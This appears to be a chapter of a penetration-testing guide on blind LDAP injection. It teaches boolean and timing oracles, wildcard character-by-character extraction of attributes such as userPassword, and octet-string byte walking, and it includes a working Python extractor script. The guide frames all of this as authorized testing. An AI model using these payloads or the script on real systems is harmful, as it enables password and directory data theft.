# Blind Extraction

When the app shows you no directory data — only a login success/failure, a "0 vs N
results" difference, a page-length change, or just a latency difference — you can still
read arbitrary attribute values **one character at a time** using the wildcard as a
boolean oracle. This is the LDAP analogue of blind SQLi, and it is the technique that
turns a "harmless" login form into full `userPassword`/`mail` disclosure.

Foundation: Chema Alonso & José Parada, *LDAP Injection & Blind LDAP Injection* (Black Hat
Europe 2008); payloads from [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/LDAP%20Injection).

---

## 1. Build the oracle first

You need a reliable TRUE/FALSE signal. Find two payloads that differ *only* in truth value
and map the responses:

```
TRUE   : ‹inject›*)(uid=*)            → login OK / ≥1 row / longer page / 200
FALSE  : ‹inject›*)(uid=zzqх‹rand›)   → login fail / 0 rows / shorter page / 302
```

Record the exact discriminator (status code, byte length, a marker string, element count,
or response time). Everything below is "ask the oracle a yes/no question".

⚑ **Normalise noise.** Timestamps, CSRF tokens, and row ordering can wobble the length.
Pin the discriminator to something stable (a specific substring, the HTTP status, or a
count) and re-baseline TRUE/FALSE a few times before trusting it.

## 2. Confirm the target exists (presence oracle)

Before walking a value, confirm the entry and attribute exist — saves a doomed char-walk:

```
‹entry-selector›)(objectClass=*          does the entry match at all?
‹entry-selector›)(userPassword=*         does it have userPassword?
admin)(mail=*                            does admin have a mail?
```

## 3. Char-by-char value extraction (wildcard narrowing) ★★

The core loop. Fix the known prefix, test each candidate character with a trailing `*`,
keep the one that returns TRUE, advance one position:

```
(&(sn=administrator)(password=A*)   : KO
(&(sn=administrator)(password=B*)   : KO
...
(&(sn=administrator)(password=M*)   : OK      → prefix "M"
(&(sn=administrator)(password=MA*)  : KO
...
(&(sn=administrator)(password=MY*)  : OK      → prefix "MY"
(&(sn=administrator)(password=MYK*) : OK      → prefix "MYK"
...
(&(sn=administrator)(password=MYKE) : OK      → no trailing * still OK → value == "MYKE"
```

As an injected HTTP field the inner clause is what you supply, e.g.:
```
search = admin*)(userPassword=M*
search = admin*)(userPassword=MY*
...
```

**Termination (§D4):** drop the `*`; if `(attr=‹prefix›)` (exact, no wildcard) is still
TRUE, the prefix *is* the whole value.

## 4. Alphabet & case

Iterate a full character set; `userPassword`/binary attrs can be case-sensitive:
```
a-z  A-Z  0-9  then symbols:  _ @ { } - / ( ) ! " $ % = ^ [ ] : ;
```
⚑ Escape `*`, `(`, `)`, `\`, NUL as `\2a \28 \29 \5c \00` when they are the *candidate*
character, or they corrupt your own filter.

## 5. Binary / OctetString attributes (`userPassword`)

`userPassword` is an **OCTET STRING**, not a plain directory string, so plain substring
matching may not behave like text. Use the octetStringMatch rule `2.5.13.18` and walk
raw bytes:
```
userPassword:2.5.13.18:=\4d           first byte == 0x4d ('M')?
userPassword:2.5.13.18:=\4d\59        first two bytes == "MY"?
```
On OpenLDAP the stored value is usually a hash (`{SSHA}…`) — extracting those bytes yields
the hash to crack offline, not the cleartext.

## 6. Length discovery

Bounding the length first turns an open-ended walk into a finite one:
- **Numeric attrs:** binary-search with `>=`/`<=` (`03` §B8).
- **String attrs:** probe fixed wildcard counts if the parser supports positional `?`,
  or simply keep char-walking until the no-wildcard exact match succeeds (§3 termination).

## 7. No-wildcard extraction (when `*` is filtered)

If the app escapes `*`, you lose substring matching but can still:
- test **exact** single chars positionally (slower, needs length), or
- use `>=`/`<=` ordinal comparisons to binary-search a char's code point, or
- fall back to **presence** and **operator** injection for enumeration rather than value
  read.

## 8. Timing oracle (last resort)

When neither rows nor a boolean diff leak, force a conditionally-expensive filter and
measure latency. LDAP has no `SLEEP()`, so you lean on cost:
- **Huge wildcard subtree scan:** `*)(objectClass=*` over a large base.
- **AD recursive membership:** `*)(memberOf:1.2.840.113556.1.4.1941:=cn=‹big-group›,...`
  (nested resolution is measurably slow — see `03` §G1).

⚑ Timing in LDAP is noisy; average 5–10 requests per bit and compare against a baseline.
It confirms injection and can carry a one-bit oracle, but it's far less reliable than SQLi
timing — prefer the boolean oracle whenever one exists.

## 9. Automation sketch

A blind extractor is a nested loop: *for each position, for each candidate char, send the
narrowing payload, check the oracle, keep the TRUE char.* Lab-only reference (point at
your own authorized target; throttle):

```python
#!/usr/bin/env python3
# AUTHORIZED TESTING ONLY — your own/in-scope target. Throttle to respect rate limits.
import requests, string, time

BASE  = "https://‹target›/directory"          # endpoint that builds the LDAP filter
ENTRY = "admin"                                # entry selector that lands in the filter
ATTR  = "userPassword"                         # attribute to read
ALPHA = string.ascii_letters + string.digits + '_@{}-/()!"$%=^[]:;'
TRUE_MARKER = "Welcome"                         # your confirmed TRUE discriminator

def oracle(prefix):
    # injects: ENTRY*)(ATTR=prefix*)   — adjust to the real parameter & template
    payload = f"{ENTRY}*)({ATTR}={prefix}*"
    r = requests.get(BASE, params={"search": payload}, timeout=10)
    time.sleep(0.2)                             # be polite / stay under rate limits
    return TRUE_MARKER in r.text

value = ""
while True:
    for c in ALPHA:
        if c in "*()\\":                        # escape chars that would break our filter
            continue
        if oracle(value + c):
            value += c
            print("[+]", value)
            break
    else:
        # no char matched → test exact (no wildcard) for termination, else stop
        break
print("extracted:", value)
```
⚑ This is intentionally minimal (single-threaded, no length pre-bound, no binary-search).
For real work, add `>=`/`<=` binary search per char (7 requests vs ~90), length discovery,
and retry/averaging for a noisy oracle. Tools in `08-methodology-and-tools.md`.

> Prove the technique on **one** character, or on your own test account's non-secret
> attribute. Do not exfiltrate other users' data or the whole directory to "demonstrate"
> blind extraction — the single-char proof plus the loop description is what a report needs.
